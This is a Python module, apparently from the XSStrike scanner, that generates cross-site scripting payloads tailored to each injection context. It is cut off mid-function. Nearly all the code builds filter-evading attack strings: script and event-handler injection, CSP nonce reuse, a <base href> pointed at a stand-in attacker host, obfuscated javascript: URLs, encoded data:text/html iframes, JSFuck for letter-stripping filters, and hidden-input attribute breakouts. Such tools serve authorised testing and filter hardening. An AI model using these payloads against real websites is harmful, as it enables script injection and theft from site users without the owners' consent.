"""
Context-dispatched XSS payload composition engine (XSStrike genGen model).

Replaces the monolithic 500-line `compose()` function with a structured
`ComposeState` container and per-context strategy handlers while keeping the
exact candidate emission order, efficiency gating, and case-library references.
"""
from __future__ import annotations

import base64
import re
from typing import Any, Callable, Iterable
from urllib.parse import quote as urlquote

from .constants import (
    DIALOG_FUNCS,
    FOCUSABLE_TAGS,
    GEN_EV,
    INNER_QUOTE_CTXS,
    JAVA_SPLIT_PROTOS,
    RAWTEXT_TRICK_TAGS,
    SINK_FALLBACK_FUNCS,
    TAG_HANDLERS,
    TAG_NATIVE_ATTR_HANDLERS,
)
from .obfuscators import (
    _throw_forms,
    _throw_ops,
    avail_funcs,
    bracket_funcs,
    encoded_funcs,
    fragment_and_bridge_funcs,
    indirect_call_funcs,
    jsfuck_funcs,
    junction_ok,
    min_eff,
    noparens_funcs,
    removed_string_pairs,
    required_ok,
    split_str,
    u6_funcs,
    u_fname,
    u_funcs,
    usable,
)
from .types import ComposeState

_FN_NAME_SPLIT_RE = re.compile(r"[(?`]")


# --- State helpers (formerly nested closures inside compose) -----------------


def _rebuild_name(
    name: str, s: str, kw: dict[str, bool], slash_ok: bool = False
) -> list[str]:
    """Call forms for one dialog name split by removed string `s`."""
    parens = kw.get("parentheses", True) and kw.get("gen_call", True)
    btick = kw.get("backtick", True) and kw.get("gen_tick", True)
    comment_ok = slash_ok and kw.get("comment_close", True)
    arg = "()" if name == "print" else "(1)"
    sp = split_str(name, s)
    out: list[str] = []
    if parens:
        out.append(f"{sp}{arg}")
        # `/**/` defeats junction needles (`alert(1)`, `alert`1``) that a
        # bare rebuilt name still trips after the inner split is deleted.
        if comment_ok:
            out.append(f"{sp}/**/{arg}")
    if btick:
        out.append(f"{sp}`1`")
        if comment_ok:
            out.append(f"{sp}/**/`1`")
    if not out:
        return _throw_forms(sp, kw, include_block_fallback=True)
    return out


def _rebuild_fn(
    s: str, kw: dict[str, bool], slash_ok: bool = False
) -> list[str]:
    """Rebuild all 4 dialog functions using removed-string splitter `s`."""
    return [
        f
        for name in DIALOG_FUNCS
        for f in _rebuild_name(name, s, kw, slash_ok)
    ]


def _sink_fns(kw: dict[str, bool]) -> list[str]:
    """Last-resort sinks (`eval`, `setTimeout`, `Function`, `fetch`, `open`)
    when every dialog name AND every call syntax is blocked."""
    return [
        tf
        for n in SINK_FALLBACK_FUNCS
        for tf in _throw_forms(n, kw, include_block_fallback=True)
    ]


def _rebuild_all(
    rsplit: list[str],
    scores: dict[str, int],
    kw: dict[str, bool],
    slash_ok: bool = False,
) -> list[str]:
    """Name-major rebuild order across all deleted-string splitters."""
    return [
        f
        for name in DIALOG_FUNCS
        for s in rsplit
        if required_ok(s, scores)
        for f in _rebuild_name(name, s, kw, slash_ok)
        if required_ok(f, scores)
    ]


def _has_top_level(fn: str, chars: str) -> bool:
    """True when any char of `chars` appears outside ()[]{} nesting in `fn`.

    A bare `,` or `=` inside an fn cannot sit in operand position:
    `''*a=b*''` makes `(''*a)` an invalid assignment target, and `''*a,b*''`
    re-parses the comma as a declarator/argument separator. Such fns are
    only valid as bare statements, arg-list entries, or declarator inits.
    """
    depth = 0
    for ch in fn:
        if ch in "([{":
            depth += 1
        elif ch in ")]}":
            depth -= 1
        elif depth == 0 and ch in chars:
            return True
    return False


def _add_candidate(
    state: ComposeState,
    payload: str,
    technique: str,
    case_ref: str,
    allow_chars: Iterable[str] | None = None,
) -> None:
    """Gate candidate through `required_ok`, annotate obfuscation technique,
    and append to `state.out`."""
    if not required_ok(payload, state.scores, allow_chars=allow_chars):
        return
    if "&#" in payload:
        technique += " (entity-encoded fn)"
    if "\\u" in payload:
        technique += " (unicode-escaped fn)"
    if (
        "['" in payload
        or '["' in payload
        or "[/" in payload
        or "..toString(" in payload
    ):
        technique += " (bracket-access fn)"
    if (
        "?.(" in payload
        or ")." in payload
        or re.search(r"\([a-z]+\)\(", payload)
        or "(0," in payload
        or "].find(" in payload
        or "Reflect.apply(" in payload
    ):
        technique += " (indirect-call fn)"
    if "[][(" in payload or "(![]+[])" in payload:
        technique += " (dynamic jsfuck)"
    if "location.hash" in payload and "url-fragment" not in technique:
        technique += " (url-fragment # bypass)"
    elif "atob`" in payload and "atob" not in technique:
        technique += " (atob base64 sink)"
    elif (
        (payload.endswith("(name)") or "location=name" in payload)
        and "window.name" not in technique
    ):
        technique += " (window.name short bridge)"
    state.out.append(
        {
            "payload": payload,
            "technique": technique,
            "case_ref": case_ref,
            "efficiency": min_eff(payload, state.scores),
        }
    )


def _shape_ok(state: ComposeState, gen_key: str | None, fn: str) -> bool:
    """Composite-probe gate: applies when `fn` uses a direct `ident()` call
    shape that the `gen_*` probe tests. Indirect call forms (`?.(`, `(fn)(`)
    and non-alphanumeric JSFuck (`[][...]`) bypass the `ident(` signature."""
    if "(" not in fn or gen_key is None:
        return True
    if "?.(" in fn or fn.startswith("(") or fn.startswith("["):
        return True
    return state.kw.get(gen_key, True)


def _attr_val(state: ComposeState, fn: str) -> str:
    """Quote an event-handler attribute value when it contains spaces
    (`onerror=...;throw 1`) so HTML tokenization does not split the attribute."""
    if " " not in fn:
        return fn
    for q in ('"', "'"):
        if q not in fn and usable(q, state.scores):
            return f"{q}{fn}{q}"
    return fn


def _slash_q(state: ComposeState) -> str:
    """Pick a surviving quote char for `/`-separated attribute chains.

    A `/` inside an unquoted attribute value is swallowed into the value
    (HTML5 attribute-value-unquoted state only stops at whitespace or `>`),
    so every `name=value` that precedes a `/` separator must carry a
    QUOTED value — `'/style=x/oncontent...'` parses `style` as one giant
    value `x/oncontent...` while `'/style='x'/oncontent...'` yields two
    real attributes."""
    if usable("'", state.scores):
        return "'"
    if usable('"', state.scores):
        return '"'
    return ""


_SEP_LABEL: dict[str, str] = {
    "/": "slash",
    "\t": "tab",
    "\x0c": "formfeed",
    "\n": "newline",
}


def _sep_extra(state: ComposeState, extra: str, sep: str) -> list[str]:
    """Per-separator `extra` tokens for joined attribute lists. A `/`
    separator needs `name=value` quoting so it is not swallowed into an
    unquoted value; ASCII-whitespace separators terminate unquoted values
    themselves, so tokens pass through raw (and survive quote-less filters).
    """
    return _slash_extra(state, extra) if sep == "/" else extra.split()


def _slash_extra(state: ComposeState, extra: str) -> list[str]:
    """Split a TAG_HANDLERS `extra` into `/`-separable tokens, quoting
    `name=value` parts so the `/` separator is not swallowed into an
    unquoted value (`type=image` -> `type='image'`). Bare names pass
    through unchanged; when no quote survives, `name=value` degrades to
    the bare attribute name (still parseable, possibly inert)."""
    q = _slash_q(state)
    out: list[str] = []
    for p in extra.split():
        if "=" not in p:
            out.append(p)
        elif q:
            n, v = p.split("=", 1)
            out.append(f"{n}={q}{v}{q}")
        elif p == "src=x":
            out.append("src")  # `<img src>` -> empty-src fetch fails -> onerror
        else:
            out.append(p.split("=", 1)[0])
    return out


def _handler_variants(state: ComposeState) -> list[tuple[str, str, str]]:
    """Return `(tag, ev, extra)` entries whose dependencies all passed."""
    return [
        (t, e, x)
        for t, e, x, deps in TAG_HANDLERS
        if all(state.kw.get(d, True) for d in deps)
    ]


def _fix_atom(state: ComposeState, key: str, word: str, s: str) -> str:
    """Split `word` with removed string `s` when its `kw` key was blocked."""
    return word if state.kw.get(key, True) else split_str(word, s)


# English-word handler/tag vocabulary for spell-check (dictionary) filters —
# these tokens pass word validation where nonce-looking `onerror`/`onfocus`
# tokens get rewritten or rejected (Brute Logic spell-checking case).
_WORD_EVENTS = (
    "oncut",
    "oncopy",
    "onblur",
    "onshow",
    "onplay",
    "onhelp",
    "ondrag",
    "ondrop",
    "onreset",
    "onsubmit",
    "onsearch",
)
_WORD_TAGS = (
    ("title", "title_tag"),
    ("form", "form_tag"),
    ("main", "main_tag"),
)


# --- Per-context composition strategies --------------------------------------


def _compose_letter_stripper(state: ComposeState) -> None:
    """Synthesize pure non-alphabetic JSFuck payloads when a letter-stripping
    filter (`/[a-zA-Z]/`) was detected via the numeric fallback probe.

    Embedding `/*{marker}*/` ensures that when a letter-stripper deletes the
    alphabetic marker `vvmxxxxxx`, the residue `/**/` in the response matches
    `_core_payload(marked, marker)` character-for-character during `--verify`.
    """
    ctx = state.ctx
    q = state.quote
    marker = state.marker
    exec_fns = jsfuck_funcs(state.kw, compact=True, eval_source=True)
    str_fns = jsfuck_funcs(state.kw, compact=True, eval_source=False)

    if ctx in ("js_raw", "attr_handler"):
        for fn in exec_fns:
            _add_candidate(
                state,
                f"{fn}/*{marker}*/",
                "non-alphabetic JSFuck execution (letter-stripper bypass)",
                "obfuscation",
            )
        for fn in str_fns:
            _add_candidate(
                state,
                f"{fn}/*{marker}*/",
                "non-alphabetic JSFuck string (eval-sink bypass)",
                "obfuscation",
            )
    elif ctx == "js_string":
        if q and usable(q, state.scores):
            for fn in exec_fns:
                _add_candidate(
                    state,
                    f"{q}-{fn}-{q}",
                    "non-alphabetic JSFuck in-string execution",
                    "js_string_exec",
                )
                if state.slash_ok and state.kw.get("semicolon", True):
                    _add_candidate(
                        state,
                        f"{q};{fn}/*{marker}*/;//",
                        "non-alphabetic JSFuck string breakout",
                        "js_string_exec",
                    )
    elif ctx == "js_template":
        if state.kw.get("interp", True):
            for fn in exec_fns:
                _add_candidate(
                    state,
                    f"${{{fn}}}/*{marker}*/",
                    "non-alphabetic JSFuck template interpolation",
                    "js_string_exec",
                )
    elif ctx == "js_lcomment":
        if state.kw.get("newline", True):
            for fn in exec_fns:
                _add_candidate(
                    state,
                    f"\n{fn}/*{marker}*/;//",
                    "non-alphabetic JSFuck line-comment breakout",
                    "js_breakout",
                )
    elif ctx == "js_bcomment":
        if state.kw.get("comment_close", True):
            for fn in exec_fns:
                _add_candidate(
                    state,
                    f"*/{fn}/*{marker}*/;//",
                    "non-alphabetic JSFuck block-comment breakout",
                    "js_breakout",
                )


def _compose_html(state: ComposeState) -> None:
    kw = state.kw
    kwv = state.kwv
    rsplit = state.rsplit
    hfuncs = state.hfuncs
    jfuncs = state.jfuncs
    fn_cap = state.fn_cap
    marker = state.marker

    if state.tags_ok:
        if not state.inert:
            if state.script_ok:
                script_fns = jfuncs or (
                    _rebuild_fn(rsplit[0], kw, state.slash_ok) if rsplit else []
                )
                if state.csp_nonce and state.space_ok:
                    for fn in script_fns[:fn_cap]:
                        if _shape_ok(state, "gen_script", fn):
                            _add_candidate(
                                state,
                                f'<script nonce="{state.csp_nonce}" {marker}>{fn}</script>',
                                "CSP nonce-reuse script injection",
                                "body_direct",
                            )
                for fn in script_fns:
                    if _shape_ok(state, "gen_script", fn):
                        _add_candidate(
                            state,
                            f"<script {marker}>{fn}</script>",
                            "script injection",
                            "body_direct",
                        )
            else:
                if kw.get("case_script", True):
                    for fn in jfuncs[:fn_cap] or (
                        _rebuild_fn(rsplit[0], kw, state.slash_ok) if rsplit else []
                    ):
                        _add_candidate(
                            state,
                            f"<ScRiPt {marker}>{fn}</ScRiPt>",
                            "case-mutated script tag",
                            "tag_removed",
                        )
                for s in rsplit[:3]:
                    for fn in jfuncs[:fn_cap] or _rebuild_fn(s, kw, state.slash_ok):
                        _add_candidate(
                            state,
                            f"{split_str('<script>', s)}{fn}/*{marker}*/"
                            f"{split_str('</script>', s)}",
                            f"nested tag-strip bypass ({s} splitter)",
                            "tag_removed",
                        )

        if state.in_head and kw.get("javascript_proto", True) and state.space_ok:
            for fn in jfuncs[:fn_cap]:
                if kw.get("meta_tag", True):
                    _add_candidate(
                        state,
                        f'<meta {marker} http-equiv="refresh" content="0;url=javascript:{fn}">',
                        "head meta-refresh javascript: URL",
                        "protocol",
                    )
                if kw.get("base_tag", True):
                    _add_candidate(
                        state,
                        f'<base {marker} href="javascript:{fn}//">',
                        "head base href javascript: URL",
                        "protocol",
                    )
        if (
            state.csp
            and (
                "'nonce-" in state.csp.lower()
                or "'strict-dynamic'" in state.csp.lower()
            )
            and "base-uri" not in state.csp.lower()
            and state.space_ok
            and kw.get("base_tag", True)
        ):
            _add_candidate(
                state,
                f'<base {marker} href="//attacker.tld/">',
                "CSP base-uri bypass (<base href>)",
                "protocol",
            )

        for tag, ev, extra, deps in TAG_HANDLERS:
            if all(kw.get(d, True) for d in deps) and state.space_ok:
                for fn in hfuncs[:fn_cap]:
                    if _shape_ok(state, GEN_EV.get(ev), fn):
                        _add_candidate(
                            state,
                            f"<{tag} {extra} {marker} {ev}={_attr_val(state, fn)}>".replace(
                                "  ", " "
                            ),
                            f"{tag} {ev} handler",
                            "body_direct",
                        )
            elif (
                not state.space_ok
                and state.seps
                and kw.get(deps[0], True)
                and kw.get(ev, True)
            ):
                for sep in state.seps:
                    s_extras = _sep_extra(state, extra, sep)
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        parts = [
                            f"<{tag}",
                            *s_extras,
                            marker,
                            f"{ev}={fn}>",
                        ]
                        _add_candidate(
                            state,
                            sep.join(p for p in parts if p),
                            f"{_SEP_LABEL[sep]}-separated {tag} {ev} handler (space bypass)",
                            "body_direct",
                        )
            else:
                # If atoms (`<tag>` and `on*`) passed and ONLY the `pair_*`
                # space-separated junction failed, `/` separates attributes
                # without needing a deleted-string splitter.
                atom_blocked = any(
                    not kw.get(d, True)
                    for d in deps
                    if not d.startswith("pair_")
                )
                if not atom_blocked and state.seps:
                    for sep in state.seps:
                        s_extras = _sep_extra(state, extra, sep)
                        for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                            parts = [
                                f"<{tag}",
                                *s_extras,
                                marker,
                                f"{ev}={fn}>",
                            ]
                            _add_candidate(
                                state,
                                sep.join(p for p in parts if p),
                                f"{_SEP_LABEL[sep]}-separated {tag} {ev} handler (pair-junction bypass)",
                                "body_direct",
                            )
                for s in rsplit[:2]:
                    tag_atom = (
                        _fix_atom(state, deps[0], "<" + tag, s)
                        if atom_blocked
                        else split_str("<" + tag, s)
                    )
                    fallback_fns = [
                        (
                            r.replace("onerror=", "self.onerror=", 1)
                            if "onerror=" in r and "self.onerror=" not in r
                            else r
                        )
                        for r in _rebuild_fn(s, kw, state.slash_ok)
                    ]
                    for fn0 in hfuncs[:fn_cap] or fallback_fns:
                        if (
                            ";" in fn0
                            or "=" in fn0
                            or fn0.startswith(("(", "["))
                            or "?.(" in fn0
                            or "/**/" in fn0
                            or ".find(" in fn0
                            or "Reflect.apply(" in fn0
                        ):
                            _add_candidate(
                                state,
                                f"{tag_atom} {extra} {marker} "
                                f"{_fix_atom(state, ev, ev, s)}={_attr_val(state, fn0)}>".replace(
                                    "  ", " "
                                ),
                                f"removed-string splitter ({s})",
                                "tag_removed",
                            )
                            continue
                        fname = _FN_NAME_SPLIT_RE.split(fn0)[0]
                        _add_candidate(
                            state,
                            f"{tag_atom} {extra} {marker} "
                            f"{_fix_atom(state, ev, ev, s)}="
                            f"{_fix_atom(state, fname, fname, s)}{fn0[len(fname):]}>".replace(
                                "  ", " "
                            ),
                            f"removed-string splitter ({s})",
                            "tag_removed",
                        )

        if kw.get("javascript_proto", True) and kw.get("proto_href", True):
            for fn in jfuncs[:fn_cap]:
                if _shape_ok(state, "gen_jsurl", fn):
                    _add_candidate(
                        state,
                        f'<a {marker} href="javascript:{fn}">XSS</a>',
                        "javascript: protocol href",
                        "protocol",
                    )
        elif kw.get("javascript_proto", True) and not kw.get("proto_href", True):
            # `javascript:` is allowed, but `href=javascript:` junction is blocked
            for fn in jfuncs[:fn_cap]:
                if state.space_ok:
                    _add_candidate(
                        state,
                        f'<a {marker} href=" javascript:{fn}">XSS</a>',
                        "whitespace-prefixed javascript: href (junction bypass)",
                        "protocol",
                    )
                if kw.get("case_proto", True):
                    _add_candidate(
                        state,
                        f'<a {marker} href="JaVaScRiPt:{fn}">XSS</a>',
                        "case-mutated javascript: href",
                        "protocol",
                    )
                if kw.get("char_ref", True):
                    _add_candidate(
                        state,
                        f'<a {marker} href="&#106;avascript:{fn}">XSS</a>',
                        "entity-encoded javascript: href (junction bypass)",
                        "protocol",
                    )
        if not kw.get("javascript_proto", True) and kw.get("case_proto", True):
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f'<a {marker} href="JaVaScRiPt:{fn}">XSS</a>',
                    "case-mutated javascript: href",
                    "protocol",
                )
        if not kw.get("javascript_proto", True):
            for key, proto in JAVA_SPLIT_PROTOS:
                if not kw.get(key, True):
                    continue
                for fn in jfuncs[:fn_cap]:
                    _add_candidate(
                        state,
                        f'<a {marker} href="{proto}{fn}">XSS</a>',
                        f"scheme-split javascript: href ({key})",
                        "protocol",
                    )
        if state.kw.get("data_html", True):
            # `data:text/html` inside iframe/object src executes as a nested
            # browsing context — the inner markup can be literal (needs
            # tags_ok), percent-encoded (double_url_lt = `%` unmangled), or
            # base64 (semicolon channel) to evade needle filters on `<svg`.
            if kw.get("iframe_tag", True):
                for fn in hfuncs[:fn_cap]:
                    _add_candidate(
                        state,
                        f'<iframe {marker} src="data:text/html,'
                        f"<svg onload={fn}>\"></iframe>",
                        "data:text/html iframe src",
                        "protocol",
                    )
                    if kw.get("double_url_lt", True):
                        inner_pct = urlquote(
                            f"<svg onload={fn}>", safe="()'`"
                        )
                        _add_candidate(
                            state,
                            f'<iframe {marker} src="data:text/html,'
                            f'{inner_pct}"></iframe>',
                            "data:text/html percent-encoded iframe src",
                            "protocol",
                        )
                    if kw.get("semicolon", True):
                        inner_b64 = base64.b64encode(
                            f"<svg onload={fn}>".encode()
                        ).decode()
                        _add_candidate(
                            state,
                            f'<iframe {marker} src="data:text/html;base64,'
                            f'{inner_b64}"></iframe>',
                            "data:text/html base64 iframe src",
                            "protocol",
                        )
            if kw.get("object_tag", True):
                for fn in hfuncs[:fn_cap]:
                    _add_candidate(
                        state,
                        f'<object {marker} data="data:text/html,'
                        f"<svg onload={fn}>\"></object>",
                        "data:text/html object data",
                        "protocol",
                    )
        if state.kw.get("data_js", True) and state.script_ok:
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f'<script {marker} src="data:text/javascript,{fn}"></script>',
                    "data:text/javascript script src",
                    "protocol",
                )
        jfns = jfuncs[:fn_cap] or (
            _rebuild_fn(rsplit[0], kw, state.slash_ok) if rsplit else []
        )
        if not kw.get("javascript_proto", True) and rsplit and jfns:
            for jfn in jfns:
                _add_candidate(
                    state,
                    f'<a {marker} href="{split_str("javascript:", rsplit[0])}'
                    f'{jfn}">XSS</a>',
                    f"removed-string splitter ({rsplit[0]})",
                    "tag_removed",
                )
        if (
            kw.get("svg_tag", True)
            and not kw.get("onload", True)
            and kw.get("case_onload", True)
        ):
            for fn in hfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"<svg {marker} OnLoAd={_attr_val(state, fn)}>",
                    "case-mutated onload handler",
                    "body_direct",
                )
        if (
            kw.get("entity_lt", True)
            and kw.get("srcdoc", True)
            and kw.get("iframe_tag", True)
            # `&lpar;`/`&rpar;`/`&sol;` are named entities — unlike `&lt`/`&gt`
            # they need their `;` to decode, so they die when `;` is stripped.
            and kw.get("semicolon", True)
            and (
                not kw.get("parentheses", True)
                or not state.script_ok
                or not kw.get("alert", True)
            )
        ):
            src_fn = (
                "alert" if kw.get("alert", True) else u_fname("alert")
            )
            _add_candidate(
                state,
                f"<iframe {marker} srcdoc=&lt;script&gt;{src_fn}&lpar;1&rpar;&lt;&sol;script&gt;></iframe>",
                "iframe srcdoc entity-encoded",
                "special_attrs",
            )
        # Spell-check vocabulary: nonce-looking handler probes all failed
        # but English-word handlers survived — a dictionary/word filter that
        # `onerror`/`onfocus` can never satisfy. Word handlers don't auto-
        # fire, so these grade on executable position.
        if not kw.get("onerror", True) and not kw.get("onfocus", True):
            for tname, tkey in _WORD_TAGS:
                if not kw.get(tkey):
                    continue
                for ev in _WORD_EVENTS:
                    if not kw.get(ev):
                        continue
                    for fn in hfuncs[:fn_cap]:
                        _add_candidate(
                            state,
                            f"<{tname} {marker} {ev}={_attr_val(state, fn)}>",
                            f"word-vocabulary tag ({tname} {ev})",
                            "body_direct",
                        )

    elif (
        usable("<", state.scores)
        and not usable(">", state.scores)
        and hfuncs
    ):
        def _name_ok(key: str) -> bool:
            if kw.get(key, True):
                return True
            e, g = kwv.get(key, ("", ""))
            return bool(e) and g == e.replace(">", "")

        slash_handlers = sorted(
            TAG_HANDLERS, key=lambda th: (th[0] != "svg", th[2] != "")
        )
        for tag, ev, extra, deps in (
            TAG_HANDLERS if state.space_ok else slash_handlers
        ):
            others = [d for d in deps if d != deps[0]]
            if (
                _name_ok(deps[0])
                and all(kw.get(d, True) for d in others)
                and state.space_ok
            ):
                for fn in hfuncs[:fn_cap]:
                    _add_candidate(
                        state,
                        f"<{tag} {extra} {marker} {ev}={fn}//".replace(
                            "  ", " "
                        ),
                        f"no greater-than ({tag} {ev})",
                        "gt_missing",
                    )
            elif (
                not state.space_ok
                and state.seps
                and _name_ok(deps[0])
                and kw.get(ev, True)
            ):
                for sep in state.seps:
                    s_extras = _sep_extra(state, extra, sep)
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        parts = [
                            f"<{tag}",
                            *s_extras,
                            marker,
                            f"{ev}={fn}//",
                        ]
                        _add_candidate(
                            state,
                            sep.join(p for p in parts if p),
                            f"{_SEP_LABEL[sep]}-separated no greater-than ({tag} {ev})",
                            "gt_missing",
                        )
    else:
        durl_lt = kwv.get("double_url_lt", ("", ""))[1] == "<"
        fw_lt = kwv.get("fullwidth_lt", ("", ""))[1] == "<"
        for active, lt_rep, gt_rep, label in (
            (durl_lt, "%3c", "%3e", "double URL-decoded angle bypass"),
            (fw_lt, "\uff1c", "\uff1e", "Unicode fullwidth NFKC angle bypass"),
        ):
            if not active:
                continue
            for fn in hfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f"{lt_rep}svg {marker} onload={_attr_val(state, fn)}{gt_rep}",
                    label,
                    "body_direct",
                    allow_chars={"<", ">"},
                )
                _add_candidate(
                    state,
                    f"{lt_rep}img src=x {marker} onerror={_attr_val(state, fn)}{gt_rep}",
                    label,
                    "body_direct",
                    allow_chars={"<", ">"},
                )
            if not state.inert:
                for fn in jfuncs[:fn_cap]:
                    _add_candidate(
                        state,
                        f"{lt_rep}script {marker}{gt_rep}{fn}{lt_rep}/script{gt_rep}",
                        label,
                        "body_direct",
                        allow_chars={"<", ">"},
                    )


def _compose_attr(state: ComposeState) -> None:
    quote = state.quote
    marker = state.marker
    fn_cap = state.fn_cap
    hfuncs = state.hfuncs
    jfuncs = state.jfuncs
    kw = state.kw

    # Direct `<meta http-equiv="refresh" content="INJ">` payload (needs 0 quote
    # or angle-bracket breakout when the reflection sits inside `content`).
    if state.meta_refresh and kw.get("javascript_proto", True):
        for fn in jfuncs[:fn_cap]:
            _add_candidate(
                state,
                f"0;url=javascript:{fn}/*{marker}*/",
                "meta-refresh content javascript: URL",
                "protocol",
            )

    if state.tags_ok and state.q_ok and quote:
        if state.csp_nonce and state.script_ok and jfuncs and state.space_ok:
            for fn in jfuncs[:fn_cap]:
                if _shape_ok(state, "gen_script", fn):
                    _add_candidate(
                        state,
                        f'{quote}><script nonce="{state.csp_nonce}" {marker}>{fn}</script>',
                        "attribute breakout -> CSP nonce script",
                        "breakout_tag",
                    )
        for tag, ev, extra in _handler_variants(state):
            for fn in hfuncs[:fn_cap]:
                if _shape_ok(state, GEN_EV.get(ev), fn) and state.space_ok:
                    _add_candidate(
                        state,
                        f"{quote}><{tag} {extra} {marker} {ev}={_attr_val(state, fn)}>".replace(
                            "  ", " "
                        ),
                        "attribute breakout -> tag",
                        "breakout_tag",
                    )
        if not state.space_ok and state.seps:
            for tag, ev, extra, deps in TAG_HANDLERS:
                if kw.get(deps[0], True) and kw.get(ev, True):
                    for sep in state.seps:
                        s_extras = _sep_extra(state, extra, sep)
                        for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                            parts = [
                                f"{quote}><{tag}",
                                *s_extras,
                                marker,
                                f"{ev}={fn}>",
                            ]
                            _add_candidate(
                                state,
                                sep.join(p for p in parts if p),
                                f"{_SEP_LABEL[sep]}-separated attribute breakout -> tag",
                                "breakout_tag",
                            )
        if state.script_ok and jfuncs and state.space_ok:
            for fn in jfuncs[:fn_cap]:
                if _shape_ok(state, "gen_script", fn):
                    _add_candidate(
                        state,
                        f"{quote}><script {marker}>{fn}</script>",
                        "attribute breakout -> script",
                        "breakout_tag",
                    )
        if state.in_head and kw.get("javascript_proto", True) and state.space_ok:
            for fn in jfuncs[:fn_cap]:
                _add_candidate(
                    state,
                    f'{quote}><meta {marker} http-equiv="refresh" content="0;url=javascript:{fn}">',
                    "attribute breakout -> meta refresh",
                    "protocol",
                )
                _add_candidate(
                    state,
                    f'{quote}><base {marker} href="javascript:{fn}//">',
                    "attribute breakout -> base href",
                    "protocol",
                )
    elif state.q_ok:
        sep = quote if quote else " "
        atag = state.attr_tag.lower() if state.attr_tag else ""
        cvis_ok = kw.get("oncontentvisibilityautostatechange", True)
        # `/`-separated content-visibility vector — the style VALUE must be
        # quoted or the following `/` is swallowed into the unquoted value.
        cvis_sl = (
            f"/style={quote}content-visibility:auto{quote}"
            "/oncontentvisibilityautostatechange="
        )

        # 1. Hidden input (`<input type="hidden">`): plain `autofocus onfocus`
        # never fires on a hidden input. Use `type=text` override when the
        # reflection precedes `type="hidden"`, and always emit the zero-
        # interaction `oncontentvisibilityautostatechange` vector (no accesskey).
        if state.hidden_input in ("locked", "overridable") and hfuncs:
            if (
                state.hidden_input == "overridable"
                and kw.get("autofocus", True)
                and kw.get("onfocus", True)
            ):
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} type=text autofocus onfocus={sep}{fn}"
                                if quote
                                else f" type=text autofocus onfocus={fn}",
                                "hidden-input type=text override + autofocus onfocus",
                                "attr_inject",
                            )
                    if quote:
                        for fn in [
                            f for f in hfuncs if " " not in f and quote in f
                        ][:fn_cap]:
                            _add_candidate(
                                state,
                                f"{sep} type=text autofocus onfocus={fn}//{marker}",
                                "hidden-input type=text unquoted handler injection",
                                "attr_inject",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/type={quote}text{quote}/autofocus/onfocus={quote}{fn}",
                            "slash-separated hidden-input type=text override",
                            "attr_inject",
                        )
            if cvis_ok:
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} style=content-visibility:auto oncontentvisibilityautostatechange={sep}{fn}"
                                if quote
                                else f" style=content-visibility:auto oncontentvisibilityautostatechange={fn}",
                                "zero-interaction hidden-input (oncontentvisibilityautostatechange)",
                                "special_attrs",
                            )
                    if quote:
                        for fn in [
                            f for f in hfuncs if " " not in f and quote in f
                        ][:fn_cap]:
                            _add_candidate(
                                state,
                                f"{sep} style=content-visibility:auto oncontentvisibilityautostatechange={fn}//{marker}",
                                "unquoted hidden-input (oncontentvisibilityautostatechange)",
                                "special_attrs",
                            )
                elif state.slash_ok and quote:
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}{cvis_sl}{quote}{fn}",
                            "slash-separated hidden-input (oncontentvisibilityautostatechange)",
                            "special_attrs",
                        )
                    for fn in [
                        f for f in hfuncs if " " not in f and quote in f
                    ][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}{cvis_sl}{fn}//{marker}",
                            "slash-separated unquoted hidden-input (oncontentvisibilityautostatechange)",
                            "special_attrs",
                        )

        # 2. `<meta>` attribute context when `<` and `>` are blocked: inject
        # `http-equiv=refresh content=0;url=javascript:...` or display:block
        # content-visibility auto-state handler.
        elif atag == "meta":
            if (
                kw.get("javascript_proto", True)
                and kw.get("semicolon", True)
                and jfuncs
            ):
                if state.space_ok:
                    for fn in jfuncs[:fn_cap]:
                        _add_candidate(
                            state,
                            f"{sep} http-equiv=refresh content={sep}0;url=javascript:{fn}"
                            if quote
                            else f" http-equiv=refresh content=0;url=javascript:{fn}",
                            "meta http-equiv=refresh attribute injection",
                            "protocol",
                        )
                elif state.slash_ok and quote:
                    for fn in [f for f in jfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/http-equiv={quote}refresh{quote}/content={quote}0;url=javascript:{fn}",
                            "slash-separated meta http-equiv=refresh attribute injection",
                            "protocol",
                        )
            if cvis_ok and hfuncs and kw.get("semicolon", True):
                m_cvis = (
                    "style=display:block;content-visibility:auto "
                    "oncontentvisibilityautostatechange="
                )
                if state.space_ok:
                    for fn in hfuncs[:fn_cap]:
                        if quote or " " not in fn:
                            _add_candidate(
                                state,
                                f"{sep} {m_cvis}{sep}{fn}"
                                if quote
                                else f" {m_cvis}{fn}",
                                "meta display:block + oncontentvisibilityautostatechange",
                                "special_attrs",
                            )
                elif state.slash_ok and quote:
                    m_sl = (
                        f"style={quote}display:block;"
                        f"content-visibility:auto{quote}/"
                        "oncontentvisibilityautostatechange="
                    )
                    for fn in [f for f in hfuncs if " " not in f][:fn_cap]:
                        _add_candidate(
                            state,
                            f"{quote}/{m_sl}{quote}{fn}",
                            "slash-separated meta oncontentvisibilityautostatechange",
                            "special_attrs",
                        )

        # 3. Non-focusable HTML elements (`<div>`, `<span>`, `<p>`, `<img>`,
        # `<body>`, `<iframe>`, ...): emit tag-native auto-fire handlers first
        # (`onload` on body/iframe, `src=x onerror` on img/video/audio), then
        # `tabindex=1 autofocus onfocus` + `oncontentvisibilityautostatechange`.
        elif atag and atag not in FOCUSABLE_TAGS and hfuncs:
            if atag in TAG_NATIVE_ATTR_HANDLERS:
                nat_ev, nat_extra, nat_gate = TAG_NATIVE_ATTR_HANDLERS[atag]
                if kw.get(nat_gate, True):
